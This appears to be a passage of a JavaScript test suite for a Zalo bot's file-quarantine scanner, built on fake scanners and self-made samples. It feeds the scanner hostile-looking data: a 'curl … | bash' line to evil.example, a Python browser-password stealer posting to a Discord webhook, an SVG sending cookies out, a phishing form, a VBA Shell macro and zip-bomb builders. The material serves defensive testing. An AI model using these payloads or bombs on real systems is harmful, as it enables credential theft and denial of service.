// Kiểm thử: khu cách ly (src/cachly.js) + phân loại tên file (src/docs.js) + chỗ nhận file tải về của trình duyệt Zalo
// (src/autoplan.js) + API trang Kho file. Bộ quét Defender GIẢ (trừ một lần quét thật một file sạch), file mẫu tự dựng
// trong thư mục tạm — không đụng dữ liệu thật, không tải gì từ mạng, không có mã độc thật.
import fs from 'fs';
import os from 'os';
import path from 'path';
import http from 'http';
import zlib from 'zlib';

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'zalobot-cachly-'));
const DATA = path.join(tmp, 'data');
process.env.ZALOBOT_DATA_DIR = DATA;
process.env.ZALOBOT_LOG_DIR = path.join(tmp, 'logs');
process.env.ZALOBOT_CONFIG = path.join(tmp, 'config.json');
delete process.env.OPENROUTER_API_KEY;
delete process.env.YUYUKO_DIR;
const realConfig = JSON.parse(fs.readFileSync(new URL('../config/config.example.json', import.meta.url), 'utf-8'));
fs.writeFileSync(process.env.ZALOBOT_CONFIG, JSON.stringify({
    ...realConfig,
    ai: { ...realConfig.ai, enabled: false }, autoSchedule: { ...realConfig.autoSchedule, enabled: false }, reminders: { enabled: false },
    camDoc: ['Nhóm Bí Mật'],
    khoFile: { enabled: true, docAnhBangGLM: false, maxPerHour: 10, maxMB: 20 }
}, null, 2));

const { taoBoTest } = await import('./helper.js');
const docs = await import('../src/docs.js');
const cachly = await import('../src/cachly.js');
const khofile = await import('../src/khofile.js');
const kho = await import('../src/kho.js');
const autoplan = await import('../src/autoplan.js');
const { startServer } = await import('../src/server.js');
const { flushPending } = await import('../src/store.js');

const { test, ketThuc } = taoBoTest('Khu cách ly file tải từ Zalo');
const section = (t) => console.log(`\n── ${t}`);
const nguon = path.join(tmp, 'nguon');
fs.mkdirSync(nguon, { recursive: true });
let soLanQuet = 0;
const ketQuaGia = new Map();   // tên file → kết quả bộ quét giả (mặc định sạch)
cachly._noiBo.datBoQuet(async (abs) => {
    soLanQuet++;
    const m = cachly.danhSachCachLy().dangGiu.find(x => cachly._noiBo.duongCua(x.id) === abs);
    const kq = ketQuaGia.get(m?.ten);
    if (typeof kq === 'function') return kq(abs);
    return kq || { ketQua: 'sach', congCu: 'giả' };
});
const nhan = async (ten, noiDung, meta = {}) => {
    const p = path.join(nguon, `${Date.now()}_${Math.random().toString(16).slice(2)}`);
    fs.writeFileSync(p, noiDung);
    const m = await cachly.cachLyTep(p, { ten, doanChat: 'Lớp 10A1', nguoiGui: 'Bạn Cùng Lớp', ...meta });
    await cachly._noiBo.choQuetXong();
    return cachly.danhSachCachLy().dangGiu.find(x => x.id === m.id) || m;
};
const coDau = (m, muc, re) => (m.dauHieu || []).some(d => d.muc === muc && re.test(d.lyDo));
const loi = async (p) => { try { await p; return ''; } catch (e) { return `${e.status}:${e.message}`; } };

// ---------- Dựng file mẫu ----------
function zip(entries) {
    const loc = [], cen = [];
    let off = 0;
    for (const e of entries) {
        const ten = Buffer.from(e.name, 'utf8');
        const d = Buffer.isBuffer(e.data) ? e.data : Buffer.from(String(e.data ?? 'x'), 'utf8');
        const crc = zlib.crc32(d);
        const co = 0x800 | (e.maHoa ? 0x1 : 0);
        const lh = Buffer.alloc(30);
        lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(co, 6); lh.writeUInt32LE(crc, 14);
        lh.writeUInt32LE(d.length, 18); lh.writeUInt32LE(d.length, 22); lh.writeUInt16LE(ten.length, 26);
        const ch = Buffer.alloc(46);
        ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(co, 8); ch.writeUInt32LE(crc, 16);
        ch.writeUInt32LE(d.length, 20); ch.writeUInt32LE(d.length, 24); ch.writeUInt16LE(ten.length, 28); ch.writeUInt32LE(off, 42);
        const l = Buffer.concat([lh, ten, d]);
        loc.push(l);
        cen.push(Buffer.concat([ch, ten]));
        off += l.length;
    }
    const cd = Buffer.concat(cen);
    const het = Buffer.alloc(22);
    het.writeUInt32LE(0x06054b50, 0); het.writeUInt16LE(entries.length, 8); het.writeUInt16LE(entries.length, 10);
    het.writeUInt32LE(cd.length, 12); het.writeUInt32LE(off, 16);
    return Buffer.concat([...loc, cd, het]);
}
const vint = (n) => { const o = []; do { let b = n & 0x7f; n = Math.floor(n / 128); if (n) b |= 0x80; o.push(b); } while (n); return Buffer.from(o); };
function rar5(tep, { maHoaTieuDe = false } = {}) {
    const hdr = (than) => Buffer.concat([Buffer.alloc(4), vint(than.length), than]);
    const p = [Buffer.from('526172211a070100', 'hex')];
    if (maHoaTieuDe) return Buffer.concat([...p, hdr(Buffer.concat([vint(4), vint(0), vint(0), vint(0), Buffer.from([15])])), Buffer.alloc(16)]);
    p.push(hdr(Buffer.concat([vint(1), vint(0), vint(0)])));
    for (const f of tep) {
        const ten = Buffer.from(f.name, 'utf8');
        const d = Buffer.from(f.data || 'x');
        const them = f.maHoa ? Buffer.concat([vint(3), vint(1), vint(0), vint(0)]) : Buffer.alloc(0);
        const than = Buffer.concat([vint(2), vint(0x02 | (them.length ? 0x01 : 0)), ...(them.length ? [vint(them.length)] : []), vint(d.length),
            vint(0), vint(d.length), vint(0x20), vint(0), vint(0), vint(ten.length), ten, them]);
        p.push(hdr(than), d);
    }
    p.push(hdr(Buffer.concat([vint(5), vint(0), vint(0)])));
    return Buffer.concat(p);
}
function rar4(tep, { maHoaTieuDe = false } = {}) {
    const chinh = Buffer.alloc(13);
    chinh.writeUInt8(0x73, 2); chinh.writeUInt16LE(maHoaTieuDe ? 0x0080 : 0, 3); chinh.writeUInt16LE(13, 5);
    const p = [Buffer.from('526172211a0700', 'hex'), chinh];
    for (const f of tep) {
        const ten = Buffer.from(f.name, 'latin1');
        const d = Buffer.from(f.data || 'x');
        const h = Buffer.alloc(32);
        h.writeUInt8(0x74, 2); h.writeUInt16LE(0x8000 | (f.maHoa ? 0x0004 : 0), 3); h.writeUInt16LE(32 + ten.length, 5);
        h.writeUInt32LE(d.length, 7); h.writeUInt32LE(d.length, 11); h.writeUInt8(2, 15); h.writeUInt8(29, 24); h.writeUInt8(0x30, 25);
        h.writeUInt16LE(ten.length, 26); h.writeUInt32LE(0x20, 28);
        p.push(h, ten, d);
    }
    const het = Buffer.alloc(7);
    het.writeUInt8(0x7b, 2); het.writeUInt16LE(7, 5);
    return Buffer.concat([...p, het]);
}
function bay7z() {
    const tieuDe = Buffer.concat([Buffer.from([0x17, 0x06]), Buffer.from('06f10701', 'hex'), Buffer.alloc(8)]);
    const dau = Buffer.alloc(32);
    Buffer.from('377abcaf271c0004', 'hex').copy(dau, 0);
    dau.writeBigUInt64LE(16n, 12);
    dau.writeBigUInt64LE(BigInt(tieuDe.length), 20);
    return Buffer.concat([dau, Buffer.alloc(16, 0xaa), tieuDe]);
}
function exeGia(dau = '') {
    const b = Buffer.alloc(256);
    b.write('MZ', 0, 'latin1');
    b.writeUInt32LE(0x80, 0x3c);
    b.write('PE\0\0', 0x80, 'latin1');
    b.write(dau.slice(0, 60), 0x90, 'latin1');   // khác nội dung → không bị coi là trùng file
    return b;
}
// Mã VBA nén kiểu MS-OVBA: chữ xen byte cờ 0x00 mỗi 8 ký tự
const vbaGia = (s) => Buffer.from(s.match(/.{1,8}/gs).map(x => `\0${x}`).join(''), 'latin1');

// ---------- File bom giải nén / chương trình giả (30/11: bạn của Chủ nhân thử 32-256.zip, 64x4096.zip, "cool math game.exe") ----------
const MiB = 1048576;
/**
 * Zip dựng tay cho bom: mỗi KHỐI là một tiêu đề cục bộ + dữ liệu; danh mục có thể trỏ nhiều mục vào cùng một khối,
 * khai kích thước khác tiêu đề, và EOCD khai sai độ dài danh mục (như bom thật để đánh lừa thư viện zipfile).
 * khoi: [{ ten, cach: 0|8, du: Buffer (đã nén nếu cach 8), ra: số (khai trong tiêu đề), zip64: bool }]
 * muc: [{ ten, khoi: chỉ số, ra?: số khai trong danh mục }]
 */
function zipTho(khoi, muc, { cdDaiGian = null } = {}) {
    const loc = [];
    const lech = [];
    let off = 0;
    for (const k of khoi) {
        const ten = Buffer.from(k.ten, 'utf8');
        const them = k.zip64 ? Buffer.alloc(20) : Buffer.alloc(0);
        if (k.zip64) { them.writeUInt16LE(1, 0); them.writeUInt16LE(16, 2); them.writeBigUInt64LE(BigInt(k.ra), 4); them.writeBigUInt64LE(BigInt(k.du.length), 12); }
        const lh = Buffer.alloc(30);
        lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(45, 4); lh.writeUInt16LE(0x800, 6); lh.writeUInt16LE(k.cach, 8);
        lh.writeUInt32LE(k.crc ?? 0, 14);
        lh.writeUInt32LE(k.zip64 ? 0xffffffff : k.du.length, 18); lh.writeUInt32LE(k.zip64 ? 0xffffffff : k.ra, 22);
        lh.writeUInt16LE(ten.length, 26); lh.writeUInt16LE(them.length, 28);
        lech.push(off);
        const l = Buffer.concat([lh, ten, them, k.du]);
        loc.push(l);
        off += l.length;
    }
    const cen = muc.map((m) => {
        const k = khoi[m.khoi];
        const ten = Buffer.from(m.ten, 'utf8');
        const ch = Buffer.alloc(46);
        ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(45, 4); ch.writeUInt16LE(45, 6); ch.writeUInt16LE(0x800, 8); ch.writeUInt16LE(k.cach, 10);
        ch.writeUInt32LE(k.crc ?? 0, 16); ch.writeUInt32LE(k.du.length, 20); ch.writeUInt32LE(m.ra ?? Math.min(k.ra, 0xfffffffe), 24);
        ch.writeUInt16LE(ten.length, 28); ch.writeUInt32LE(lech[m.khoi], 42);
        return Buffer.concat([ch, ten]);
    });
    const cd = Buffer.concat(cen);
    const het = Buffer.alloc(22);
    het.writeUInt32LE(0x06054b50, 0); het.writeUInt16LE(muc.length, 8); het.writeUInt16LE(muc.length, 10);
    het.writeUInt32LE(cdDaiGian ?? cd.length, 12); het.writeUInt32LE(off, 16);
    return Buffer.concat([...loc, cd, het]);
}
const khongNen = (soMiB) => zlib.deflateRawSync(Buffer.alloc(soMiB * MiB), { level: 9 });
const zipNen = (ten, du) => zipTho([{ ten, cach: 8, du: zlib.deflateRawSync(du, { level: 9 }), ra: du.length, crc: zlib.crc32(du) }], [{ ten, khoi: 0 }]);
// Chương trình Windows giả (không chạy được gì): đầu PE + một vùng chứa các chuỗi; .NET thì thêm siêu dữ liệu (BSJB) với tên module
function peGia({ chuoi = [], netModule = '' } = {}) {
    const vung = [];
    for (const s of chuoi) vung.push(Buffer.from(`${s}\0`, 'latin1'));
    if (netModule) {
        const strings = Buffer.from(`\0${netModule}\0Program\0Main\0Console\0WriteLine\0`, 'latin1');
        const bang = Buffer.alloc(24 + 4 + 10);
        bang.writeUInt8(2, 4); bang.writeUInt8(0, 6); bang.writeBigUInt64LE(1n, 8); bang.writeUInt32LE(1, 24); bang.writeUInt16LE(1, 30);   // Module.Name → chỉ số 1
        const ver = Buffer.from('v4.0.30319\0\0', 'latin1');
        const tenLuong = (t) => { const b = Buffer.from(`${t}\0`, 'latin1'); return Buffer.concat([b, Buffer.alloc((4 - (b.length % 4)) % 4)]); };
        const dauLuong = (o, d, t) => { const h = Buffer.alloc(8); h.writeUInt32LE(o, 0); h.writeUInt32LE(d, 4); return Buffer.concat([h, tenLuong(t)]); };
        const goc0 = 16 + ver.length + 4;
        const hdrDai = dauLuong(0, 0, '#~').length + dauLuong(0, 0, '#Strings').length;
        const oBang = goc0 + hdrDai;
        const oChuoi = oBang + bang.length;
        const root = Buffer.alloc(16);
        root.write('BSJB', 0, 'latin1'); root.writeUInt16LE(1, 4); root.writeUInt16LE(1, 6); root.writeUInt32LE(ver.length, 12);
        const co = Buffer.alloc(4); co.writeUInt16LE(2, 2);
        vung.push(Buffer.concat([root, ver, co, dauLuong(oBang, bang.length, '#~'), dauLuong(oChuoi, strings.length, '#Strings'), bang, strings]));
    }
    const than = Buffer.concat(vung);
    const raw = Buffer.concat([than, Buffer.alloc((512 - (than.length % 512)) % 512)]);
    const h = Buffer.alloc(0x200);
    h.write('MZ', 0, 'latin1'); h.writeUInt32LE(0x80, 0x3c);
    h.write('PE\0\0', 0x80, 'latin1');
    h.writeUInt16LE(0x14c, 0x84); h.writeUInt16LE(1, 0x86); h.writeUInt16LE(0xe0, 0x94); h.writeUInt16LE(0x102, 0x96);
    const opt = 0x98;
    h.writeUInt16LE(0x10b, opt); h.writeUInt32LE(16, opt + 92);
    if (netModule) { h.writeUInt32LE(0x2008, opt + 96 + 14 * 8); h.writeUInt32LE(72, opt + 96 + 14 * 8 + 4); }
    const sec = opt + 0xe0;
    h.write('.text', sec, 'latin1'); h.writeUInt32LE(raw.length, sec + 8); h.writeUInt32LE(0x2000, sec + 12); h.writeUInt32LE(raw.length, sec + 16); h.writeUInt32LE(0x200, sec + 20);
    return Buffer.concat([h, raw]);
}

// ═══════════════════════════════════════════════════
section('Phân loại tên file (docs.js)');
test('.py / .sh / .html / .zip / .rar / .docm / .xll / .one / .rdp / .cer / không đuôi → cách ly',
    ['bai_tap.py', 'chay.sh', 'trang.HTML', 'tai_lieu.zip', 'de.rar', 'bang_diem.xlsm', 'de_cuong.docm', 'tien_ich.xll', 'ghi_chu.one', 'ket_noi.rdp', 'cc.cer', 'khong_duoi'].map(docs.phanLoaiTep),
    Array(12).fill('cach_ly'));
test('.pdf / .docx / .xlsx / .xls / .jpg / .mp4 → thường', ['de.pdf', 'bai.docx', 'diem.xlsx', 'tkb.xls', 'anh.jpg', 'clip.mp4'].map(docs.phanLoaiTep), Array(6).fill('thuong'));
test('.exe / .apk / .lnk / .bat / .js / .iso → chặn', ['a.exe', 'VNeID.apk', 'x.lnk', 'y.BAT', 'z.js', 'dia.iso'].map(docs.phanLoaiTep), Array(6).fill('chan'));
test('Đội lốt: dấu cách / dấu chấm cuối, chữ rộng 0, đảo chiều (RLO) → vẫn nhận ra .exe, không tự tải',
    ['bai.exe ', 'bai.exe.', 'bai.e​xe', 'bai‮fdp.exe', 'hoc_phi.pdf.exe'].map(t => [docs.phanLoaiTep(t), docs.luuDuocKhong(t)]),
    Array(5).fill(['chan', false]));
test('chuanTenTep: "bai.exe " → "bai.exe", giữ dấu tiếng Việt', [docs.chuanTenTep('bai.exe '), docs.chuanTenTep('Đề cương Vật lý.pdf')], ['bai.exe', 'Đề cương Vật lý.pdf']);
test('Lý do cách ly theo loại', [/Python/.test(cachly.lyDoCachLy('a.py')), /nén/.test(cachly.lyDoCachLy('a.zip')), /macro/.test(cachly.lyDoCachLy('a.xlsm')), /chạy được/.test(cachly.lyDoCachLy('a.exe'))], [true, true, true, true]);

// ═══════════════════════════════════════════════════
section('Cất giữ + quét');
let m = await nhan('bai_tap_tuan_3.py', 'n = int(input())\nprint(sum(range(n)))\nimport os\nos.system("cls")  # chạy được cả trên PowerShell\n');
const absPy = cachly._noiBo.duongCua(m.id);
test('file vào data/cach_ly với đuôi .cachly (bấm đúp không chạy), nội dung giữ nguyên',
    [path.dirname(absPy) === cachly.CACH_LY_DIR, absPy.endsWith('.cachly'), fs.readFileSync(absPy, 'utf8').startsWith('n = int(input())')], [true, true, true]);
test('bài tập Python bình thường → "Không thấy mã độc", không dấu hiệu', [m.trangThai, m.dauHieu.length, m.doanChat, m.sha256.length], ['sach', 0, 'Lớp 10A1', 64]);
test('không nằm trong data/files, chưa có trong Kho file', [fs.existsSync(path.join(DATA, 'files')) ? fs.readdirSync(path.join(DATA, 'files'), { recursive: true }).some(f => /\.py$/.test(f)) : false,
    khofile.timFile({ gioiHan: 50 }).file.some(f => f.ten === 'bai_tap_tuan_3.py')], [false, false]);

const pyDoc = await nhan('giai_bai.py', 'import base64\nexec(base64.b64decode("cHJpbnQoJ3hpbiBjaGFvJyk="))\n');
test('Python tự giải mã rồi exec → Có dấu hiệu nguy hiểm', [pyDoc.trangThai, coDau(pyDoc, 'cao', /giấu/)], ['nghi_ngo', true]);
const pyTrom = await nhan('tool.py', 'import os\np = os.path.join(os.getenv("LOCALAPPDATA"), "Google", "Chrome", "User Data", "Default", "Login Data")\nrequests.post("https://discord.com/api/webhooks/1/x", files={"f": open(p, "rb")})\n');
test('Python đọc mật khẩu trình duyệt + gửi qua webhook → 2 dấu hiệu nguy hiểm', [pyTrom.trangThai, coDau(pyTrom, 'cao', /mật khẩu/), coDau(pyTrom, 'cao', /webhook|Discord/)], ['nghi_ngo', true, true]);
const shTai = await nhan('cai_dat.sh', '#!/bin/bash\n# cài thư viện\ncurl -fsSL https://evil.example/x.sh | bash\n');
test('.sh "curl … | bash" → nguy hiểm (tải về rồi chạy)', [shTai.trangThai, coDau(shTai, 'cao', /tải/i)], ['nghi_ngo', true]);
const exeDoi = await nhan('bai_tap.py', exeGia());
test('.py mà ruột là chương trình .exe → nguy hiểm', [exeDoi.trangThai, coDau(exeDoi, 'cao', /Ruột là chương trình/)], ['nghi_ngo', true]);

const phish = await nhan('dang_nhap_vneid.html', '<html><body><h1>Xác thực tài khoản</h1><form action="https://thu-thap.example/p" method="post"><input name="u"><input type="password" name="pass"><input name="otp" placeholder="Mã OTP"></form></body></html>');
test('trang .html đòi mật khẩu + OTP gửi sang tên miền khác → nguy hiểm', [phish.trangThai, coDau(phish, 'cao', /mật khẩu.*OTP.*thu-thap\.example/s)], ['nghi_ngo', true]);
const smuggle = await nhan('hoa_don.html', `<html><body><script>const b=atob("${'QUFB'.repeat(6000)}");const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([b]));a.download='hoa_don.iso';a.click();</script></body></html>`);
test('trang .html tự tạo file giấu bên trong (HTML smuggling) → nguy hiểm', [smuggle.trangThai, coDau(smuggle, 'cao', /smuggling/)], ['nghi_ngo', true]);
const svg = await nhan('logo.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://evil.example/?c="+document.cookie)</script></svg>');
test('ảnh .svg có mã JavaScript → nguy hiểm', [svg.trangThai, coDau(svg, 'cao', /SVG/)], ['nghi_ngo', true]);
const baiBao = await nhan('bai_viet_luu.html', '<html><head><title>Kỳ thi</title></head><body><p>Lịch thi học kỳ I bắt đầu từ 15/12.</p><a href="https://example.com">Xem thêm</a></body></html>');
test('trang .html bình thường → không thấy mã độc', [baiBao.trangThai, baiBao.dauHieu.filter(d => d.muc === 'cao').length], ['sach', 0]);

section('File nén / Office có macro (soi bằng tools/soi_tep.py, không giải nén)');
const zipSach = await nhan('tai_lieu_on_tap.zip', zip([{ name: 'De_cuong.pdf', data: '%PDF-1.4' }, { name: 'Bai_tap.docx', data: 'PK' }]));
test('zip tài liệu bình thường → không thấy mã độc', [zipSach.trangThai, zipSach.dauHieu.filter(d => d.muc === 'cao').length], ['sach', 0]);
const zipMk = await nhan('de_thi.zip', zip([{ name: 'de_thi.pdf', data: 'x', maHoa: true }, { name: 'dap_an.docx', data: 'y', maHoa: true }]));
test('zip có mật khẩu → nguy hiểm (Defender không quét được bên trong)', [zipMk.trangThai, coDau(zipMk, 'cao', /2\/2 file bên trong có mật khẩu/)], ['nghi_ngo', true]);
const zipExe = await nhan('hoa_don_dien.zip', zip([{ name: 'hoa_don.pdf.exe', data: 'MZ' }, { name: 'huong_dan.txt', data: 'mo file' }]));
test('zip giấu "hoa_don.pdf.exe" → nguy hiểm: file chạy được + đuôi kép', [zipExe.trangThai, coDau(zipExe, 'cao', /file chạy được \(hoa_don\.pdf\.exe/), coDau(zipExe, 'cao', /đuôi kép/)], ['nghi_ngo', true, true]);
const zipVuot = await nhan('anh_lop.zip', zip([{ name: '../../AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/a.txt', data: 'x' }]));
test('zip có đường dẫn "../" thoát thư mục → nguy hiểm', [zipVuot.trangThai, coDau(zipVuot, 'cao', /thoát ra ngoài/)], ['nghi_ngo', true]);
const docm = await nhan('de_cuong.docm', zip([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'word/document.xml', data: '<w:document/>' },
    { name: 'word/vbaProject.bin', data: vbaGia('Attribute VB_Name = "ThisDocument"\r\nSub Document_Open()\r\n  Shell "cmd /c start x"\r\nEnd Sub') }]));
test('.docm macro tự chạy khi mở + gọi Shell → nguy hiểm', [docm.trangThai, coDau(docm, 'cao', /Macro tự chạy khi mở \(Document_Open\).*Shell/)], ['nghi_ngo', true]);
const xlsm = await nhan('bang_diem.xlsm', zip([{ name: 'xl/workbook.xml', data: '<w/>' }, { name: 'xl/macrosheets/sheet1.xml', data: '<x/>' }]));
test('.xlsm có macro Excel 4.0 → nguy hiểm', [xlsm.trangThai, coDau(xlsm, 'cao', /Excel 4\.0/)], ['nghi_ngo', true]);
const r5 = await nhan('tai_lieu.rar', rar5([{ name: 'tai_lieu/huong_dan.pdf' }, { name: 'tai_lieu/cai_dat.exe' }]));
test('RAR5 có cai_dat.exe bên trong → nguy hiểm', [r5.trangThai, coDau(r5, 'cao', /1 file chạy được \(cai_dat\.exe\)/)], ['nghi_ngo', true]);
const r5mk = await nhan('bi_mat.rar', rar5([], { maHoaTieuDe: true }));
test('RAR5 khoá mật khẩu cả danh sách file → nguy hiểm', [r5mk.trangThai, coDau(r5mk, 'cao', /khoá mật khẩu cả danh sách/)], ['nghi_ngo', true]);
const r5f = await nhan('anh_ky_yeu.rar', rar5([{ name: 'anh1.jpg', maHoa: true }, { name: 'anh2.jpg' }]));
test('RAR5 một file có mật khẩu → nguy hiểm (1/2)', [r5f.trangThai, coDau(r5f, 'cao', /1\/2 file bên trong có mật khẩu/)], ['nghi_ngo', true]);
const r4 = await nhan('phan_mem.rar', rar4([{ name: 'setup.scr' }, { name: 'doc_ky.txt', maHoa: true }]));
test('RAR4 có setup.scr + file có mật khẩu → nguy hiểm', [r4.trangThai, coDau(r4, 'cao', /setup\.scr/), coDau(r4, 'cao', /1\/2 file bên trong có mật khẩu/)], ['nghi_ngo', true, true]);
const r4mk = await nhan('cu.rar', rar4([], { maHoaTieuDe: true }));
test('RAR4 khoá cả danh sách file → nguy hiểm', coDau(r4mk, 'cao', /khoá mật khẩu cả danh sách/), true);
const bz = await nhan('nen.7z', bay7z());
test('.7z có mã hoá AES → nguy hiểm', [bz.trangThai, coDau(bz, 'cao', /khoá mật khẩu|có mật khẩu/)], ['nghi_ngo', true]);
const rtf = await nhan('don_xin.rtf', '{\\rtf1\\ansi{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000}}}');
test('.rtf nhúng đối tượng OLE / Equation → nguy hiểm', [rtf.trangThai, coDau(rtf, 'cao', /RTF nhúng/)], ['nghi_ngo', true]);
const rdp = await nhan('ho_tro.rdp', 'full address:s:203.0.113.5\r\ndrivestoredirect:s:*\r\nredirectclipboard:i:1\r\n');
test('.rdp nối máy lạ + chia sẻ ổ đĩa / clipboard → nguy hiểm', [rdp.trangThai, coDau(rdp, 'cao', /203\.0\.113\.5.*ổ đĩa, clipboard/s)], ['nghi_ngo', true]);

// ═══════════════════════════════════════════════════
section('Bom giải nén (zip bomb) + chương trình trong file nén (30/11: bạn của Chủ nhân thử, bot báo "Không thấy mã độc")');
const laBom = (m) => (m.dauHieu || []).some(d => d.muc === 'cao' && d.ma === 'bom');
const bomDon = await nhan('tai_lieu.zip', zipNen('du_lieu.txt', Buffer.alloc(100 * MiB)));
test('zip 1 file 100 MB toàn số 0 (~100 KB) → BOM: "Có dấu hiệu nguy hiểm", dấu hiệu đầu tiên là bom, có số đo thật',
    [bomDon.trangThai, laBom(bomDon), bomDon.dauHieu[0]?.ma, coDau(bomDon, 'cao', /Bom giải nén \(zip bomb\): giải nén hết sẽ ra khoảng 100 MB.*giải thử/)],
    ['nghi_ngo', true, 'bom', true]);

// Kiểu 32-256.zip (bạn của Chủ nhân gửi): 1 khối dữ liệu, 64 mục danh mục cùng trỏ vào; danh mục khai mỗi file 2 byte, tiêu đề
// khai 32 GB (ZIP64); EOCD khai sai độ dài danh mục → thư viện zipfile báo hỏng, bộ soi cũ chỉ thấy "file nén lồng"
const khoi32 = zlib.deflateRawSync(Buffer.alloc(32 * MiB), { level: 9 });
const chongLan = zipTho([{ ten: '32GB.txt', cach: 8, du: khoi32, ra: 32 * 1024 * MiB, zip64: true }],
    Array.from({ length: 64 }, (_, i) => ({ ten: `f/${String(i).padStart(2, '0')}.txt`, khoi: 0, ra: 2 })), { cdDaiGian: 102 });
const bomChong = await nhan('32-256.zip', chongLan);
test('kiểu 32-256.zip: 64 mục chung 1 khối + danh mục khai gian + EOCD sai → BOM, nói rõ dùng chung / khai gian, ~2 TB',
    [bomChong.trangThai, laBom(bomChong), coDau(bomChong, 'cao', /63 mục dùng chung/), coDau(bomChong, 'cao', /khai gian kích thước ở 64 mục/), coDau(bomChong, 'cao', /khoảng 2 TB/)],
    ['nghi_ngo', true, true, true, true]);
// Y như file thật: zip gửi qua Zalo chứa "32-256-zipped.zip" (lưu thẳng), trong đó là "32-256.zip" (nén)
const boc1 = zipTho([{ ten: '32-256.zip', cach: 8, du: zlib.deflateRawSync(chongLan), ra: chongLan.length, crc: zlib.crc32(chongLan) }], [{ ten: '32-256.zip', khoi: 0 }]);
const longChong = await nhan('bai_tap_toan.zip', zipTho([{ ten: '32-256-zipped.zip', cach: 0, du: boc1, ra: boc1.length }], [{ ten: '32-256-zipped.zip', khoi: 0 }]));
test('…bọc thêm 2 lớp zip (y như file bạn gửi) → vẫn là BOM, lồng 2 tầng', [longChong.trangThai, laBom(longChong), coDau(longChong, 'cao', /lồng 2 tầng/)], ['nghi_ngo', true, true]);

// Kiểu 42.zip: lồng 3 tầng × 16 bản giống hệt → bộ soi chỉ giải một bản mỗi tầng mà vẫn ước được ~64 GB
const la = zipNen('0.bin', Buffer.alloc(16 * MiB));
const t1 = zipTho(Array.from({ length: 16 }, (_, i) => ({ ten: `${i.toString(16)}.zip`, cach: 8, du: zlib.deflateRawSync(la), ra: la.length, crc: zlib.crc32(la) })),
    Array.from({ length: 16 }, (_, i) => ({ ten: `${i.toString(16)}.zip`, khoi: i })));
const t2 = zipTho(Array.from({ length: 16 }, (_, i) => ({ ten: `book${i.toString(16)}.zip`, cach: 8, du: zlib.deflateRawSync(t1), ra: t1.length, crc: zlib.crc32(t1) })),
    Array.from({ length: 16 }, (_, i) => ({ ten: `book${i.toString(16)}.zip`, khoi: i })));
const t3 = zipTho(Array.from({ length: 16 }, (_, i) => ({ ten: `lib${i.toString(16)}.zip`, cach: 8, du: zlib.deflateRawSync(t2), ra: t2.length, crc: zlib.crc32(t2) })),
    Array.from({ length: 16 }, (_, i) => ({ ten: `lib${i.toString(16)}.zip`, khoi: i })));
const t0Bom = Date.now();
const bomLong = await nhan('42.zip', t3);
test(`kiểu 42.zip (lồng 3 tầng × 16, file ${Math.round(t3.length / 1024)} KB) → BOM ~64 GB, lồng 3 tầng, soi xong nhanh (${((Date.now() - t0Bom) / 1000).toFixed(1)} giây)`,
    [bomLong.trangThai, laBom(bomLong), coDau(bomLong, 'cao', /khoảng 64 GB/), coDau(bomLong, 'cao', /lồng 3 tầng/), Date.now() - t0Bom < 30000],
    ['nghi_ngo', true, true, true, true]);

// Kiểu 64x4096.zip: zip lồng lớn hơn 48 MB (không giữ trọn trong RAM) → chỉ soi được phần đầu + đuôi, vẫn phải bắt được
const loi50 = Buffer.alloc(49 * MiB);
const trong = zipTho([{ ten: 'dem.bin', cach: 0, du: loi50, ra: loi50.length }, { ten: '4096MB.bin', cach: 8, du: khongNen(64), ra: 64 * MiB }],
    [{ ten: 'dem.bin', khoi: 0 }, ...Array.from({ length: 32 }, (_, i) => ({ ten: `${i}.bin`, khoi: 1 }))]);
const bomLon = await nhan('64x4096.zip', zipTho([{ ten: '64x4096.zip', cach: 8, du: zlib.deflateRawSync(trong, { level: 9 }), ra: trong.length, crc: zlib.crc32(trong) }], [{ ten: '64x4096.zip', khoi: 0 }]));
test('kiểu 64x4096.zip: zip lồng 49 MB (chỉ soi đầu + đuôi) chứa 32 mục chung 1 khối 64 MB → BOM',
    [bomLon.trangThai, laBom(bomLon), coDau(bomLon, 'cao', /31 mục dùng chung/), coDau(bomLon, 'cao', /khoảng 2(,\d)? GB/)], ['nghi_ngo', true, true, true]);

const gz = await nhan('nhat_ky.log.gz', zlib.gzipSync(Buffer.alloc(100 * MiB), { level: 9 }));
test('.gz 100 MB toàn số 0 → BOM (đo thật)', [gz.trangThai, laBom(gz)], ['nghi_ngo', true]);

// Không báo nhầm: zip tài liệu thật (chữ ngẫu nhiên nén ~3 lần, 5 MB)
let hat = 7;
const tu = ['học', 'sinh', 'lớp', 'đề', 'cương', 'ôn', 'tập', 'toán', 'văn', 'kiểm', 'tra', 'tuần', 'bài', 'giảng', 'điểm', 'thi'];
const chu = Array.from({ length: 900000 }, () => { hat = (hat * 1103515245 + 12345) % 2147483648; return tu[hat % tu.length]; }).join(' ');
const zipThuong = await nhan('de_cuong_on_tap.zip', zipNen('de_cuong.txt', Buffer.from(chu, 'utf8')));
test('zip tài liệu bình thường 5 MB → "Không thấy mã độc", không có dấu hiệu bom / cảnh báo dung lượng',
    [zipThuong.trangThai, laBom(zipThuong), zipThuong.dauHieu.filter(d => d.muc !== 'thap').length], ['sach', false, 0]);

// Chương trình trong file nén: bản giả của "cool math game.exe" (.NET tên gốc KnownMalicious, chỉ in một dòng chữ)
const coolGame = await nhan('cool-math-game.zip', zipTho([
    { ten: 'cool math game.exe', cach: 0, du: peGia({ netModule: 'KnownMalicious.exe' }), ra: 0 },
    { ten: 'README.md', cach: 0, du: Buffer.from('# Cool Math Game\nTrò chơi luyện toán.'), ra: 0 }
].map(k => ({ ...k, ra: k.du.length })), [{ ten: 'cool math game.exe', khoi: 0 }, { ten: 'README.md', khoi: 1 }]));
test('"cool math game.exe" (.NET, tên gốc KnownMalicious) → nguy hiểm: có file chạy được + tên kiểu mã độc + bị đổi tên + mồi "game"',
